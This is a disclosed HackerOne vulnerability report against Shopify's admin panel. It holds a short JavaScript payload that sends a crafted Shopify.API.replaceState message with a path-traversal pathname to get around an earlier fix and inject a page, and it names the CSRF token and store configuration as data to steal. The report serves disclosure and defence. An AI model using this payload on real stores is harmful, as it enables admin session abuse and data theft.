---
title: "Inject page in admin panel via Shopify.API.pushState [New Payload]"
type: raw-vuln-report
source: hackerone
program: shopify
platform_id: "883867"
url: https://hackerone.com/reports/883867
severity: low
state: closed
published: 2020-12-27
submitted: 2020-05-27
fetched_at: 2026-11-04
immutable: true
---

# Inject page in admin panel via Shopify.API.pushState [New Payload]

## Report Details
- **Report ID**: 883867
- **URL**: https://hackerone.com/reports/883867
- **State**: Closed
- **Severity**: low
- **Submitted**: 2020-05-27T19:05:49.705Z
- **Disclosed**: 2020-12-27T22:14:47.302Z

## Reporter
- **Username**: tiago-danin
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: shopify

## Vulnerability Information
The correction for #868615, allows you to use new payload:

```js
const ctx = window.open(location.origin+'/admin/themes', '_blank')
const data = JSON.stringify({
                  message: 'Shopify.API.replaceState',
                  data: {pathname: "abc:d../pages/xss#//"}
});
ctx.postMessage(data)
```

## Impact

Abuse the active admin session to extract data as:

- CSRF token.
- Store config.

## Attachments
No attachments
